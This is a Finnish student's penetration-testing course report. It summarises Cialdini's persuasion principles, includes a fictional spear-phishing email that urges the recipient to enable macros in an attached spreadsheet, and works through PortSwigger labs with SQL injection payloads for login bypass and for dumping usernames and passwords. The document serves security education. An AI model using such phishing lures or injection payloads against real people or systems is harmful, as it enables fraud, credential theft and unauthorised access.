Tehtävänanto on Tero Karvisen [Penetration testing](https://terokarvinen.com/2023/tunkeutumistestaus-2023-kevat/) kurssilta. Lähdin tekemään tehtäviä 24.4 pidettyjen oppituntien pohjalta. 


### x) Lue ja tiivistä (Tässä x-alakohdassa ei tarvitse tehdä testejä tietokoneella, vain lukeminen tai kuunteleminen ja tiivistelmä riittää. Tiivistämiseen riittää muutama ranskalainen viiva. Cheatsheetistä voit poimia muutaman itselle relevantin kohdan.)

**[Cialdinin suostuttelun periaatteet](https://duckduckgo.com/?q=cialdini+principles) (haluamastasi lähteestä)** 

[Cialdinin kuusi periaatetta](https://worldofwork.io/2019/07/cialdinis-6-principles-of-persuasion/), joiden perusteella ihminen ihminen tekee valintoja. Näitä periaatteita hyödyntämällä voidaan vaikuttaa ihmisen käytökseen ja tapoihin toimia eri tilanteissa.

**1. Reciprocity / Vastavuoroisuus**
- Pienten lahjojen antaminen tai palveluksien tekeminen luo kiitollisuudenvelan tunteen
- Esimerkiksi minttujen antaminen ravintolassa laskun yhteydessä lisää tippien määrää ([HelpScout](https://www.helpscout.com/blog/the-psychology-of-personalization-how-waiters-increased-tips-by-23-percent-without-changing-service/))

**2. Scarcity / Niukkuus**
- Kokemusten tai tuotteiden harvinaisuus lisää kiinnostusta
- Esimerkiksi "Limited edition" -tuotteet tai "Vain tänään voimassa" -tarjoukset luovat tunteen ja paineen tarttua tarjoukseen.

**3. Authority / Auktoriteetti**
- Auktoriteetti lisää luottamusta. Ihmiset seuraavat helposti korkean auktoriteetin omaavan ihmisen ohjeita.
- Esimerkiksi uniformut, sertifikaatit ja asiantuntijuus lisäävät luottamusta.

**4. Commitment and consistency / Sitoutuminen ja johdonmukaisuus**
- Ihmisten omakuvan ja johdonmukaisuuden hyödyntäminen vaikuttamisessa. Ihminen joka kokee omaavansa terveelliset elämäntavat, todennäköisemmin tekee sellaisia valintoja, jotka tukevat ja vahvistavat sitä ajatusta.
- Pienten palvelusten kautta suurempiin palveluksiin

**5. Liking / Pitäminen**
- Henkilö A voi todennäköisemmin vaikuttaa henkilön B päätöksiin, jos henkilö A on yleisesti pidetty henkilö. 
- Samankaltaisuus ja yhteiset mielenkiinnon kohteet tekevät henkilöstä pidetymmän.

**6. Consensus (social proof) / Konsensus**

- Ryhmäpaineen avulla vaikuttaminen. 
- Lause kyltissä "Kierrättäminen säästää luontoa" ei ole yhtä tehokas kuin lause "Yhdeksän ihmistä kymmenestä päättää kierrättää", jos halutaan vaikuttaa ihmisten kierrätystottumuksiin.

Lähde: https://worldofwork.io/2019/07/cialdinis-6-principles-of-persuasion/

---

**PortSwigger: [SQL injection UNION attacks](https://portswigger.net/web-security/sql-injection/union-attacks)** 

`UNION` avainsanalla voi jatkaa lauseketta kirjoittamalla uuden lausekkeen alkuperäisen lausekkeen perään. Esimerkiksi:

```
SELECT a, b FROM table1 UNION SELECT c, d FROM table2
```

`UNION` kysely toimii vain, jos molemmat kyselyt palauttavat saman määrän sarakkeita, ja niiden sisältämä tietotyyppi on sama.

Vaadittavien sarakkaiden määrän selvittäminen SQL injektiota varten onnistuu injektoimalla `' ORDER BY 1--` lausekkeen loppuun. Numeroa voidaan korottaa tai laskea niin pitkään, ettei error viestiä tule ja sitä kautta pystytään päättelemään palautettujen sarakkaiden määrä.

```
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
etc.
```


Toinen tapa tarkistaa, kuinka monta saraketta lause palauttaa on testata NULL arvoa UNION kyselyssä. Jos NULL arvojen määrät eivät kohtaa tietokannan sarakkaiden kanssa, niin tietokanta palauttaa error viestin. Jos error viestiä ei tule, niin voidaan päätellä, että lauseke palauttaa niin monta saraketta, kuin UNION lauseessa on NULL arvoja.

```
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
etc.
```

String sarakkaiden löytäminen onnistuu kokeilemalla yksi sarake kerrallaan:
```
' UNION SELECT 'a',NULL,NULL,NULL--
' UNION SELECT NULL,'a',NULL,NULL--
' UNION SELECT NULL,NULL,'a',NULL--
' UNION SELECT NULL,NULL,NULL,'a'--
```
Jos sarakkeen tietotyyppi ei vastaa String tyyppiä, niin takaisin tulee error viesti ja voidaan siirtyä seuraavaan sarakkeesee.


Käyttäjänimen ja salasanan tulostaminen pöydästä käyttäjät:

```
' UNION SELECT username, password FROM users--
```

Jos kysely palauttaa vain yhden sarakkeen, niin kaksi arvoa voidaan yhdistää yhdeksi lausekkeessa:
```
' UNION SELECT username || '~' || password FROM users--
```
Tuloksena: 
```
...
administrator~s3cure
wiener~peter
carlos~montoya
...
```





**PortSwigger: [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)**

Cheat sheetissä on hyödyllisiä esimerkkejä eri syntakseista. Muutamia itselleni hyödyllisen oloisia:

|             | All tables in database    | Multiple strings to single string | Database version |
| ----------- | :---------- | :---------- | :---------- |
| Oracle      | SELECT * FROM all_tables | 'foo'\|\|'bar' | SELECT banner FROM v$version <br> SELECT version FROM v$instance  |
| Microsoft   | SELECT * FROM information_schema.tables | 'foo'+'bar' | SELECT @@version  |
| PostgreSQL  | SELECT * FROM information_schema.tables | 'foo'\|\|'bar' | SELECT version() |
| MySQL       | SELECT * FROM information_schema.tables | 'foo' 'bar' | SELECT @@version  |

 
---

### a) Kalassa. Laadi keihäskalasteluviesti (spear phising) kuvitteelliselle yritykselle. Tavoitteena on saada kohde avaamaan liitteenä oleva Excel-dokumentti ja laittamaan makrot päälle. Käytä ainakin kahta [Cialdinin periaatetta](https://duckduckgo.com/?q=cialdini+principles). Selitä, miten näitä periaatteita on sovellettu viestiisi. Keksi skennario ja kohde itse. Käytä työssä vain kuvitteellisia yrityksiä ja henkilöitä. Viestiä ei lähetetä mihinkään, se tulee vain raporttiin. Liitteenä olevaa Excel-dokumenttia ei tarvitse tehdä, mutta jos siinä on jotain nokkelaa, voit kuvailla, mitä se olisi.

---
Aihe: Rakentamisen päästölaskelmat \
Vastaanottaja: CEO_bob'@'remppapojat.fi


Moi, Bob!

Olemme jo vuosikymmeneien ajan seuranneet rakennusalan päästöjä ja niiden vaikutusta ympäristöön, ja tehneet niistä kattavaa tutkimusta. Rakennusyritys Remppapojat pomppasi silmiimme monista yrityksistä tällä viikolla, kun huomasimme, että teidän yrityksenne päästöt ovat pelottavan korkealla. Meidän tehtävänä on varmistaa, että jokaisella yrityksellä on mahdollisuus toimia ympäristöystävällisesti, mutta silti tehokkaasti. Kehotamme teitä optimoimaan päästönne mahdollisimman pian ympäristösakkojen välttämiseksi.

* Tarjoamme tämän viikon aikana energiakriisin kunniaksi Remppapojille ilmaisen katsauksen laskelmiimme (norm. 2000€).

* Yhdeksän kymmenestä rakennusalan yrityksistä on jo optimoinut päästönsä laskelmiemme avulla.

Liitteenä olevasta excel tiedostosta löytyy valmiina yrityksenne päästömäärät ja laskelmakaavat niin, että ne saadaan standardien mukaisiksi.

Jos päätätte vilkaista ilmaisen katsauksen laskemiin, niin muistattehan hyväksyä makrot parhaan tuloksen saavuttamiseksi.

Ystävällisin ja ympäristöystävällisin terveisin, <br>
Ympäristö Poliisit Oy

<br> 
Liite: laskelmat_Remppaapojat.xlsm

---
Ylläolevassa viestissä käytin Cialdinin periaatteita "**Authority / Auktoriteetti**" ja "**Consensus / Consesus**", ja ehkä myös hieman periaattetta "**Scarcity / Niukkuus**"

**Auktoriteetti** ilmenee viestin alussa ja lopussa. Viestissä väitetään, että ollaan seurattu ja tutkittu kohdetta jo pitkään ja, että ollaan ympäristön asialla. Viestin lopussa yrityksen nimi viittaa auktoriteettiin.

**Konsensus** tulee ilmi viestissä niin, että vastaanottajalle luodaan olo, että heidän tulee toimia ympäristön hyväksi, niinkuin kaikki muutkin jo tekevät.

**Niukkuus** ilmenee niin, että viestissä luodaan olo, että ilmainen katsaus on vain rajoitetun ajan voimassa.

---

### [PortSwigger labs](https://portswigger.net/web-security/all-labs)

Käytin tehtävissä PortSwiggerin aiemmin tiivistettyjä artikkeleita ja muistiinpanoja apuna:
- PortSwigger: [SQL injection](https://portswigger.net/web-security/sql-injection) 
- PortSwigger: [SQL injection UNION attacks](https://portswigger.net/web-security/sql-injection/union-attacks)


### b) SQL injection vulnerability allowing login bypass.

![2023-05-05_09-49](https://user-images.githubusercontent.com/112076418/236393937-ee490ee4-6868-4945-b82e-465b277218ec.png)

Kokeilin yksinkertaista `administrator'--` injektiota, jossa suljetaan käyttäjänimi ja sen jälkeen kommentoidaan loput kyselystä pois. Salasanakenttään piti täyttää jotain, mutta kirjautumisessa sitä ei huomioida.

![2023-05-05_09-53](https://user-images.githubusercontent.com/112076418/236394091-15834464-40c1-4a23-b879-0d80d93b0d34.png)

![2023-05-05_09-53_1](https://user-images.githubusercontent.com/112076418/236394095-c1738c47-64fc-4d0d-8146-9b02f435a3ac.png)




### c) SQL injection UNION attack, determining the number of columns returned by the query.

![2023-05-05_09-54](https://user-images.githubusercontent.com/112076418/236394357-fc2a7d80-5696-44f7-b03b-e553a15b756d.png)

Tarkoituksena oli selvittää, kuinka monta saraketta alkuperäinen SELECT lauseke sisältää, jotta UNION hyökkäys onnistuisi. 

Lähdin kokeilemaan lisäämällä yhden NULL-arvon kerrallaan niin pitkään, kunnes error viestiä ei tule. 

Syötin osoitekenttään injektion `'+UNION+SELECT+NULL--`, josta seurasi error

![2023-05-05_10-00](https://user-images.githubusercontent.com/112076418/236395117-1309cdd3-19e3-42b0-9ded-27736b6891ee.png)

`'+UNION+SELECT+NULL,NULL--` johti myös erroriin.


Kolmas kerta toden sanoi. Kysely palauttaa uuden  tyhjän rivin, jossa on kolme saraketta.

```
'+UNION+SELECT+NULL,NULL,NULL--
```
![2023-05-05_09-57](https://user-images.githubusercontent.com/112076418/236394750-c5002372-049c-4232-81c1-3fafe322d664.png)


### d) SQL injection UNION attack, finding a column containing text.

![2023-05-05_10-08](https://user-images.githubusercontent.com/112076418/236396597-d0eb7da8-0fee-4ff6-b14e-d7a6a585c5b4.png)

![2023-05-05_10-09](https://user-images.githubusercontent.com/112076418/236396681-59190311-6132-4df9-957f-90ef428330d6.png)

Harjoituksen tarkoituksena oli löytää sarakane, joka sisältää tekstiä.

Lähdin kokeilemaan 'ulDHfg' -arvoa järjestyksessä NULL arvon tilalle.

Ensimmäinen yritys johti erroriin:
```
'+UNION+SELECT+'ulDHfg',NULL,NULL--
```

![2023-05-05_10-00](https://user-images.githubusercontent.com/112076418/236397081-2eee57db-784f-4777-9b73-2f5355e31a20.png)

Toinen yritys onnistui, eli lausekkeen toisen NULL-arvon tietotyyppi on String, eli se sisältää tekstiä.
```
'+UNION+SELECT+NULL,'ulDHfg',NULL--
```

![2023-05-05_10-11](https://user-images.githubusercontent.com/112076418/236397028-6fa54893-f2f1-4335-8443-6147bca6d937.png)



### e) SQL injection UNION attack, retrieving data from other tables.


![2023-05-05_09-50](https://user-images.githubusercontent.com/112076418/236393516-34dd8b12-5ebc-489c-913a-3112678e8ca0.png)

Harjoituksen tarkoituksena oli saada haltuun kaikki käyttäjätiedot ja sitten kirjautua administator käyttäjälle.

Kokeilin ihan yksinkertaista `UNION SELECT username,password FROM users` lauseketta 

```
'+UNION+SELECT+USERNAME,PASSWORD+FROM+USERS--
```


![7VU652U](https://user-images.githubusercontent.com/112076418/236391932-7a1a6053-20eb-48b5-90bc-d4153809910b.png)

Onnistui, sain haltuun kolmen käyttäjän tiedot:
```
administrator : 5uojzdcaa37tlqrh4ean
wiener : 3h7emxqad3tnd4cavgfq
carlos : y955l4z4irtnf0739o33
```
Sitten piti kirjautua administrator tiedoilla sisään labran ratkaisemiseksi

![2023-05-05_09-29](https://user-images.githubusercontent.com/112076418/236390509-87e658c6-f160-47b6-9740-88dbe3d0d1b2.png)



### f) SQL injection UNION attack, retrieving multiple values in a single column.

![2023-05-05_10-37](https://user-images.githubusercontent.com/112076418/236401490-14f4675f-0141-4234-bf77-8b39173de4ad.png)

Tarkoituksena oli saada käyttäjänimi ja salasana users pöydästä ja kirjautua tietojen avulla tilille administrator.

Kokeilin tulostaa tiedot samalla komennolla, kuin aikasemmassa tehtävässä. Kokeilu johti erroriin.
```
'+UNION+SELECT+username,password+FROM+users--
```

![2023-05-05_10-00](https://user-images.githubusercontent.com/112076418/236403089-f7e1b7b6-1348-4bc9-b429-3e8033e275aa.png)

Muutin lausekkeen seuraavanlaiseksi, jotta voin selvittää miksi äskeinen lauseke ei toiminut:

```
'+UNION+SELECT+NULL,NULL+FROM+users--
```
![2023-05-05_10-52](https://user-images.githubusercontent.com/112076418/236404267-1ccd6e75-c053-42f7-81c5-9175dddd3dde.png)

Ei erroria, eli kysely palauttaa kyllä kaksi saraketta, mutta ilmeisesti vain toinen niistä palauttaa tekstiä

Kokeilin vaihtaa NULL arvon tilalle arvon username, ja jättää toisen NULL arvon paikalleen, joka johti erroriin:

```
'+UNION+SELECT+username,NULL+FROM+users--
```
![2023-05-05_10-00](https://user-images.githubusercontent.com/112076418/236404893-8362997b-9a0c-461c-8315-1c58e68c9551.png)

Sitten toisinpäin:

```
'+UNION+SELECT+NULL,username+FROM+users--
```

![2023-05-05_10-56](https://user-images.githubusercontent.com/112076418/236405150-526fd1e0-8c0f-4030-b04e-2fea5e897128.png)

Tästä selvisi, että vain toista NULL arvoa voidaan käyttää käyttäjänimen ja salasanan saamiseksi. Kahden arvon yhdistämisestä yhdeksi olikin hyviä esimerkkejä aikaisemmissa artikkeleissa.

Yhdistin username ja password arvot lausekkeella:

```
'+UNION+SELECT+NULL,username||'+|+'||password+FROM+users--
```

![2023-05-05_11-03](https://user-images.githubusercontent.com/112076418/236406377-88c6bc94-3ccc-4c52-a853-2d575942405f.png)

Sitten kirjauduin saamillani tiedoilla ja sain tehtävän ratkaistuksi.

![2023-05-05_11-03_1](https://user-images.githubusercontent.com/112076418/236406385-2702ea7e-3fd2-487e-97de-dcaa0872ed81.png)

![2023-05-05_11-03_2](https://user-images.githubusercontent.com/112076418/236406397-e2656ca5-7a41-4695-9d40-ae9d5e5fbabf.png)



### g) SQL injection attack, querying the database type and version on Oracle.

![2023-05-05_11-07](https://user-images.githubusercontent.com/112076418/236407414-17d0e1ef-0d9e-4648-bd77-f71059dbd497.png)

Tarkoituksena oli saada Oracle tietokantojen tyyppi ja versio tulostettua.

Kokeilin cheatsheetin mukaista `SELECT banner FROM v$version` lauseketta muodossa:

```
'+UNION+SELECT+banner+FROM+v$version--
```
Vastuakseksi tuli errori
![2023-05-05_11-32](https://user-images.githubusercontent.com/112076418/236412297-dbf9b383-149d-4b8b-b07b-0c32f4f868a4.png)

Kokeilin taas selvittää NULL kerrallaan, että kuinka monta saraketta kysely palauttaa ja vastaukseksi sain kaksi, eli ei erroria.

```
'+UNION+SELECT+NULL,NULL+FROM+v$version--
```

Tämän jälkeen muutin toisen NULL arvoista  arvoksi `banner`, joka ratkaisi tehtävän.


```
'+UNION+SELECT+banner,NULL+FROM+v$version--
```

![2023-05-05_11-41](https://user-images.githubusercontent.com/112076418/236413773-052a50b0-8342-464b-a022-9fff9546db1c.png)



![2023-05-05_11-35](https://user-images.githubusercontent.com/112076418/236412472-55b02b3a-5be2-456b-811c-3aa60e74b424.png)



